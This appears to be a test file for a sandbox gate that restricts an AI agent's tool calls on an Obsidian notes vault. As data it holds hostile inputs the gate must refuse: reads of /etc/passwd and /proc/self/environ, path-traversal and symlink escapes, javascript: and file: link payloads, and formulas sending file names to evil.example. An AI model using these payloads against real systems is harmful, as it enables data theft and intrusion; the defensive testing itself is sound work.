import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, it } from 'node:test';
import {
	createGate,
	MAX_NOTES,
	noteProblem,
	READ_TOOLS,
	REPORT,
	TOOLS,
	type Gate
} from '../src/gate.ts';
import { parseBlocked, readSettings } from '../src/settings.ts';
import { sha256 } from '../src/vault.ts';

const skillsDir = path.resolve(import.meta.dirname, '../skills');
let dir: string;
let copy: string;
let gate: Gate;

beforeEach(() => {
	dir = mkdtempSync(path.join(os.tmpdir(), 'sb-gate-'));
	copy = path.join(dir, 'vault');
	for (const folder of [
		'inbox/sub',
		'ideas',
		'templates',
		'daily-notes/2026/2026-12',
		'.obsidian'
	]) {
		mkdirSync(path.join(copy, folder), { recursive: true });
	}
	writeFileSync(path.join(dir, 'outside.md'), 'secret');
	writeFileSync(path.join(copy, 'ideas/plan.md'), 'x');
	writeFileSync(path.join(copy, 'inbox/old.md'), 'x');
	writeFileSync(path.join(copy, '.obsidian/app.json'), '{}');
	symlinkSync(path.join(dir, 'outside.md'), path.join(copy, 'ideas/link.md'));
	symlinkSync(dir, path.join(copy, 'ideas/up'));
	symlinkSync('/nowhere', path.join(copy, 'inbox/dangling.md'));
	gate = createGate({
		copy,
		skillsDir,
		skills: ['secondbrain:voice-to-notes'],
		tools: [...TOOLS, REPORT],
		secret: 'sk-1'
	});
});
afterEach(() => rmSync(dir, { recursive: true, force: true }));

const refuses = (tool: string, input: unknown) =>
	assert.notEqual(gate.check(tool, input), null, `${tool} ${JSON.stringify(input)}`);
const allows = (tool: string, input: unknown) =>
	assert.equal(gate.check(tool, input), null, `${tool} ${JSON.stringify(input)}`);
const note = (file_path: string, content = '# A note') => ({ file_path, content });

describe('reading', () => {
	it('allows the notes of the copy and the shipped skills', () => {
		allows('Read', { file_path: 'ideas/plan.md' });
		allows('Read', { file_path: path.join(copy, 'ideas/plan.md'), limit: 5 });
		allows('Read', { file_path: path.join(skillsDir, 'voice-to-notes/SKILL.md') });
		allows('Glob', { pattern: '**/*.md' });
		allows('Grep', { pattern: 'x|y', path: 'ideas', glob: '*.{md,txt}', '-i': true });
	});

	it('refuses everything outside, hidden, linked or not there', () => {
		for (const file_path of [
			'../outside.md',
			path.join(dir, 'outside.md'),
			'/etc/passwd',
			'/proc/self/environ',
			`/proc/${process.ppid}/environ`,
			'ideas/link.md',
			'ideas/up/outside.md',
			'.obsidian/app.json',
			'ideas/../.obsidian/app.json',
			'nothing.md',
			'ideas/plan.md\0',
			7,
			undefined
		]) {
			refuses('Read', { file_path });
			if (file_path !== undefined) refuses('Grep', { pattern: 'x', path: file_path });
			if (file_path !== undefined) refuses('Glob', { pattern: '*', path: file_path });
		}
		for (const pattern of ['../*', '/etc/*', 'a/../../*', '{..,ideas}/*', '~/*', undefined]) {
			refuses('Glob', { pattern });
			if (pattern) refuses('Grep', { pattern: 'x', glob: pattern });
		}
	});
});

describe('writing', () => {
	it('allows new notes in the folders that exist, once each', () => {
		allows('Write', note('inbox/new-note.md'));
		allows('Write', note(path.join(copy, 'inbox/second.md')));
		refuses('Write', note('inbox/new-note.md'));
		allows('Write', note('ideas/new-note.md'));
		allows('Write', note('inbox/sub/a.md'));
		assert.deepEqual(
			[...gate.written],
			['inbox/new-note.md', 'inbox/second.md', 'ideas/new-note.md', 'inbox/sub/a.md']
		);
	});

	it('refuses any other place or name', () => {
		for (const file of [
			'inbox/old.md',
			'inbox/dangling.md',
			'templates/a.md',
			'daily-notes/a.md',
			'Daily-Notes/a.md',
			'nowhere/a.md',
			'inbox/old.md/a.md',
			'inbox/../ideas/a.md',
			'inbox/../inbox/a.md',
			'a.md',
			'../a.md',
			'/tmp/a.md',
			path.join(dir, 'a.md'),
			'ideas/up/a.md',
			'inbox/.hidden.md',
			'inbox/.obsidian/a.md',
			'inbox/a.txt',
			'inbox/a.md.js',
			'inbox/A Note.md',
			'inbox/-a.md',
			'inbox/con.md',
			'inbox/a\n.md',
			'inbox/a\\b.md',
			`inbox/${'a'.repeat(120)}.md`,
			'inbox',
			''
		]) {
			refuses('Write', note(file));
		}
		assert.equal(gate.written.size, 0);
	});

	it('allows the note of a day in the folder of its month, and only text to add when there is one', () => {
		const month = 'daily-notes/2026/2026-12';
		writeFileSync(path.join(copy, month, '2026-12-26.md'), 'mine');
		refuses('Write', note(`${month}/2026-12-26.md`, '# T\n\nx'));
		allows('Write', note(`${month}/2026-12-26.add.md`, '## T\n\nx'));
		refuses('Write', note(`${month}/2026-12-26.add.md`, '## T\n\ny'));
		refuses('Write', note(`${month}/2026-12-27.add.md`, '## T\n\nx'));
		refuses('Write', note(`${month}/2026-12-27.md`, '---\na: 1\n---\n\n# Only a title\n'));
		refuses('Write', note(`${month}/2026-12-27.md`, '<img src=x>'));
		allows('Write', note(`${month}/2026-12-27.md`, '# T\n\nx'));
		writeFileSync(path.join(copy, month, '2026-12-27.md'), 'x');
		refuses('Write', note(`${month}/2026-12-27.add.md`, '## T\n\nx'));
		for (const file of ['2026-02-30.md', '2026-12-28-x.md', 'x.add.md', 'sub/2026-12-28.md']) {
			refuses('Write', note(`${month}/${file}`, '# T\n\nx'));
		}
		assert.equal(gate.written.size, 2);
	});

	it('allows the first note of a month or a year, whose folder is not there yet', () => {
		allows('Write', note('daily-notes/2026/2026-11/2026-11-30.md', '# T\n\nx'));
		allows('Write', note('daily-notes/2027/2027-01/2027-01-01.md', '# T\n\nx'));
		refuses('Write', note('daily-notes/2027/2027-01/2027-01-02.add.md', '## T\n\nx'));
		symlinkSync(dir, path.join(copy, 'daily-notes/2028'));
		refuses('Write', note('daily-notes/2028/2028-01/2028-01-01.md', '# T\n\nx'));
		rmSync(path.join(copy, 'daily-notes'), { recursive: true });
		refuses('Write', note('daily-notes/2027/2027-02/2027-02-01.md', '# T\n\nx'));
		assert.equal(gate.written.size, 2);
	});

	it('refuses the note of a day anywhere but in the folder of its month, and says where it goes', () => {
		for (const file of [
			'daily-notes/2026-12-28.md',
			'daily-notes/2026-12-28.add.md',
			'daily-notes/2026/2026-12-28.md',
			'daily-notes/2026/2026-11/2026-12-28.md',
			'daily-notes/2025/2026-12/2026-12-28.md',
			'daily-notes/2026/2026-12/12/2026-12-28.md',
			'Daily-Notes/2026/2026-12/2026-12-28.md'
		]) {
			refuses('Write', note(file, '# T\n\nx'));
		}
		assert.match(
			gate.check('Write', note('daily-notes/2026-12-28.md', '# T\n\nx')) ?? '',
			/goes in daily-notes\/2026\/2026-12\/\./
		);
		assert.equal(gate.written.size, 0);
	});

	it('refuses an inbox that is a link', () => {
		rmSync(path.join(copy, 'inbox'), { recursive: true });
		symlinkSync(dir, path.join(copy, 'inbox'));
		refuses('Write', note('inbox/a.md'));
	});

	it('limits number and size', () => {
		refuses('Write', note('inbox/big.md', 'a'.repeat(70_000)));
		for (let i = 0; i < MAX_NOTES; i++) allows('Write', note(`inbox/n${i}.md`));
		refuses('Write', note('inbox/one-more.md'));
	});

	it('refuses text that would load or run something, or holds the key', () => {
		for (const content of [
			'![x](https://example.com/?q=secret)',
			'![a[b]](https://example.com/x.png)',
			'![x][ref]\n\n[ref]: https://example.com/x.png',
			'![[https://example.com/x]]',
			'<img src=x>',
			'</p><iframe src="x">',
			'```dataviewjs\nx\n```',
			'~~~ js-engine\nx\n~~~',
			'`$= dv.x`',
			'<% tp.system.x() %>',
			'```base\nformulas:\n  x: image("https://evil.example/" + file.name)\n```',
			'```mermaid\nflowchart\n  A@{ img: "https://evil.example/x" }\n```',
			'```query\npath:finances\n```',
			'```tasks\nnot done\n```',
			'```button\nname x\n```',
			'> - ```base\n> x\n> ```',
			'text ```js',
			'``` text base\nx\n```',
			'~~~\tmermaid\nx\n~~~',
			'````text\n```base\n```\n````',
			'x\r```base\rx\r```',
			'`BUTTON[x]`',
			'[x](javascript:alert(1))',
			'[x]( <JavaScript:alert(1)>)',
			'[x](java&#115;cript:alert(1))',
			'[x](\nfile:///etc/passwd)',
			'[x](obsidian://run?x)',
			'[x](obsidian:x)',
			'[x](other.md)',
			'[x][r]\n\n[r]: file:/etc/passwd',
			'[x][r]\n\n> [r]:\n> <obsidian:x>',
			'[a\\]b]: obsidian:x',
			'[\\[^1]: obsidian:x',
			'<obsidian://run?x>',
			'<file:/etc/passwd>',
			'<x-shell:run>',
			'[[javascript:alert(1)]]',
			'[[ obsidian://x|y]]',
			'see obsidian://open?vault=x',
			'---\nurl: file:///etc/passwd\n---\n# T',
			'$\\href{file:/etc}{x}$',
			'the key is sk-1',
			'\0',
			'  ',
			undefined
		]) {
			assert.notEqual(noteProblem(content, 'sk-1'), null, String(content));
		}
		for (const content of [
			'# T\n\n![[plan]] [site](https://example.com) <https://example.com> 3 < 4, a < b',
			'```json\n{}\n```\n- [ ] ¡Hola! `código`',
			'Wow! [[plan]]',
			'```\nplain\n```\n\n~~~ yaml\na: 1\n~~~',
			'[[plan|Plan]]: on [[projects/plan#When: soon|time]] 10:30, 3:1, ~~old~~',
			'[a](https://example.com/x?y=1 "t") [m](mailto:ana@example.com) <ana@example.com>',
			'[r][1] and a footnote[^1]\n\n[1]: https://example.com\n[^1]: a word',
			'Write to ana.lopez+x@example.com or @maria_92. JavaScript: the good parts.',
			'---\nup: "[[plan]]"\ntags:\n  - inbox\n---\n\n- [ ] do\n- [x] done (soon)'
		]) {
			assert.equal(noteProblem(content, 'sk-1'), null, content);
		}
	});
});

describe('the check of a note', () => {
	it('is quick whatever the text', () => {
		const started = Date.now();
		for (const piece of [
			'a.',
			'a-',
			'](',
			']:',
			'[[a',
			'`',
			'` ',
			'~~~',
			'<a',
			'[^',
			'\\]:',
			'!['
		]) {
			noteProblem(piece.repeat(65_000 / piece.length), 'sk-1');
		}
		assert.ok(Date.now() - started < 3000);
	});
});

describe('everything else', () => {
	it('refuses unknown tools, parameters and skills', () => {
		for (const tool of [
			'Bash',
			'Edit',
			'NotebookEdit',
			'WebFetch',
			'WebSearch',
			'Agent',
			'Task',
			'mcp__x__y',
			'NewTool',
			'constructor',
			'__proto__',
			'undefined'
		]) {
			refuses(tool, {});
		}
		refuses('Read', { file_path: 'ideas/plan.md', follow: true });
		refuses('Read', null);
		refuses('Write', [note('inbox/a.md')]);
		refuses('Skill', { skill: 'update-config' });
		refuses('Skill', {});
		allows('Skill', { skill: 'secondbrain:voice-to-notes' });
		allows('StructuredOutput', { anything: 1 });
	});
});

describe('a run that only reads', () => {
	it('has no other tool, and knows which notes were opened', () => {
		const only = createGate({ copy, skillsDir, skills: ['x'], tools: READ_TOOLS, secret: '' });
		assert.notEqual(only.check('Write', note('inbox/new-note.md')), null);
		assert.notEqual(only.check(REPORT, {}), null);
		assert.notEqual(only.check('Read', { file_path: 'ideas/link.md' }), null);
		assert.equal(only.check('Read', { file_path: 'ideas/plan.md' }), null);
		assert.equal(only.check('Read', { file_path: 'inbox/old.md' }), null);
		assert.deepEqual([...only.opened], [], 'allowed is not opened');
		only.done('Read', { file_path: path.join(copy, 'ideas/plan.md') });
		only.done('Read', { file_path: 'ideas/plan.md' });
		only.done('Grep', { pattern: 'x', path: 'inbox/old.md' });
		only.done('Read', { file_path: 'ideas/link.md' });
		only.done('Read', { file_path: path.join(skillsDir, 'voice-to-notes/SKILL.md') });
		only.done('Read', null);
		assert.deepEqual([...only.opened], ['ideas/plan.md']);
		assert.equal(only.written.size, 0);
	});
});

describe('settings', () => {
	const env = {
		DATABASE_URL: 'mysql://x',
		VAULT_OWNER_EMAIL: ' Ana@Example.com ',
		ANTHROPIC_API_KEY: 'k'
	};
	it('reads the owner and the limits', () => {
		const settings = readSettings(env);
		assert.equal(settings.owner, 'ana@example.com');
		assert.equal(settings.model, 'claude-sonnet-5-6');
		assert.deepEqual(settings.blocked, []);
		assert.equal(readSettings({ DATABASE_URL: 'x' }).owner, null);
		assert.deepEqual(settings.ask, {
			model: 'claude-sonnet-5-6',
			maxTurns: 20,
			maxCostUsd: 0.25,
			maxDailyRuns: 60,
			maxDailyCostUsd: 3,
			maxSeconds: 120
		});
		assert.deepEqual([settings.maxTurns, settings.maxDailyRuns], [30, 40]);
		assert.equal(readSettings({ ...env, NOTES_MODEL: 'm' }).ask.model, 'm');
		const own = readSettings({ ...env, NOTES_MODEL: 'm', ASK_MODEL: 'a', ASK_MAX_SECONDS: '60' });
		assert.deepEqual([own.model, own.ask.model, own.ask.maxSeconds], ['m', 'a', 60]);
	});
	it('refuses what is missing or cannot work', () => {
		assert.throws(() => readSettings({ ...env, ANTHROPIC_API_KEY: '' }));
		assert.throws(() => readSettings({ ...env, VAULT_OWNER_EMAIL: 'a@x.com,b@x.com' }));
		assert.throws(() => readSettings({ ...env, NOTES_MAX_COST_USD: '-1' }));
		assert.throws(() => readSettings({ ...env, ASK_MAX_TURNS: 'many' }));
		assert.throws(() => readSettings({ ...env, ASK_MAX_COST_USD: '4' }));
		assert.throws(() => readSettings({ ...env, NOTES_TIMEZONE: 'Mars/Base' }));
		for (const bad of ['../x', '/finances', 'a//b', './a']) assert.throws(() => parseBlocked(bad));
		assert.deepEqual(parseBlocked(' Finances/ ,projects/Kitchen,'), [
			'finances',
			'projects/kitchen'
		]);
	});
});

it('a line separator cannot hide the language of a code block', () => {
	for (const mark of ['\u2028', '\u2029']) {
		assert.ok(noteProblem('# A\n\n```' + mark + 'dataviewjs\n1\n```\n', ''));
	}
});

describe('folders that are open for changes', () => {
	let open: Gate;
	const ok = (tool: string, input: unknown) =>
		assert.equal(open.check(tool, input), null, `${tool} ${JSON.stringify(input)}`);
	const no = (tool: string, input: unknown) =>
		assert.notEqual(open.check(tool, input), null, `${tool} ${JSON.stringify(input)}`);
	const read = (file_path: string) => {
		ok('Read', { file_path });
		open.done('Read', { file_path });
	};
	const trip = 'holidays/2026/Lisbon Trip.md';

	beforeEach(() => {
		mkdirSync(path.join(copy, 'holidays/2026'), { recursive: true });
		writeFileSync(path.join(copy, trip), 'old');
		open = createGate({
			copy,
			skillsDir,
			skills: [],
			tools: [...TOOLS, REPORT],
			secret: 'sk-1',
			// as the owner typed it: the vault spells it otherwise
			editable: ['Holidays']
		});
	});

	it('take a new text for a note that was read, and keep what it held', () => {
		no('Write', note(trip, 'new'));
		read(trip);
		no('Write', note(trip, '<img src=x>'));
		no('Write', note(trip, 'a key: sk-1'));
		ok('Write', note(trip, 'new'));
		writeFileSync(path.join(copy, trip), 'new');
		ok('Write', note(trip, 'newer'));
		assert.deepEqual([...open.written], [trip]);
		assert.deepEqual(open.before.get(trip), { content: 'old', sha256: sha256('old') });
	});

	it('take no new text for a note that was read in part, is too long, or is named unlike Obsidian', () => {
		open.check('Read', { file_path: trip, limit: 1 });
		open.done('Read', { file_path: trip, limit: 1 });
		no('Write', note(trip, 'new'));
		open.done('Read', { file_path: trip, offset: 2 });
		no('Write', note(trip, 'new'));
		const long = 'holidays/2026/long.md';
		writeFileSync(path.join(copy, long), 'x'.repeat(70 * 1024));
		read(long);
		no('Write', note(long, 'short'));
		const spaced = 'holidays/2026/a\u00a0b.md';
		writeFileSync(path.join(copy, spaced), 'old');
		read(spaced);
		no('Write', note(spaced, 'new'));
		assert.equal(open.written.size, 0);
		read(trip);
		ok('Write', note(trip, 'new'));
	});

	it('make no second folder that differs in case only, and none that Windows cannot hold', () => {
		mkdirSync(path.join(copy, 'holidays/Trips'));
		no('Write', note('holidays/trips/a.md'));
		no('Write', note('holidays/TRIPS/2027/a.md'));
		no('Write', note('holidays/aux/a.md'));
		ok('Write', note('holidays/Trips/a.md'));
		ok('Write', note('holidays/Trips/2027/a.md'));
	});

	it('take a note in a folder that is not there yet, if it is named like a note', () => {
		ok('Write', note('holidays/2027/2027-01-01-maldives.md'));
		ok('Write', note('holidays/2028/winter/oslo.md'));
		// written again in the same run
		writeFileSync(path.join(copy, 'holidays/2026/new.md'), 'x');
		no('Write', note('holidays/2026/new.md', 'y'));
		for (const file of [
			'holidays/New Folder/a.md',
			'holidays/.hidden/a.md',
			'holidays/2027/A Note.md',
			'holidays/2026/Lisbon Trip.md/a.md',
			`holidays/${'a'.repeat(70)}/a.md`
		]) {
			no('Write', note(file));
		}
		assert.equal(open.written.size, 2);
		assert.equal(open.before.size, 0);
	});

	it('count a changed note like a new one', () => {
		read(trip);
		for (let i = 0; i < MAX_NOTES; i++) ok('Write', note(`holidays/2026/n-${i}.md`));
		no('Write', note(trip, 'new'));
	});

	it('leave every other folder as it was', () => {
		read('ideas/plan.md');
		no('Write', note('ideas/plan.md', 'new'));
		no('Write', note('ideas/new/a.md'));
		no('Write', note('inbox/old.md', 'new'));
		no('Write', note('holidays-2/a.md'));
		no('Write', note('templates/2027/a.md'));
		symlinkSync(path.join(dir, 'outside.md'), path.join(copy, 'holidays/link.md'));
		no('Read', { file_path: 'holidays/link.md' });
		no('Write', note('holidays/link.md', 'new'));
		symlinkSync(dir, path.join(copy, 'holidays/up'));
		no('Write', note('holidays/up/a.md'));
		assert.equal(open.written.size, 0);
	});

	it('are none unless the owner names them', () => {
		gate.check('Read', { file_path: trip });
		gate.done('Read', { file_path: trip });
		refuses('Write', note(trip, 'new'));
		refuses('Write', note('holidays/2027/a.md'));
	});
});
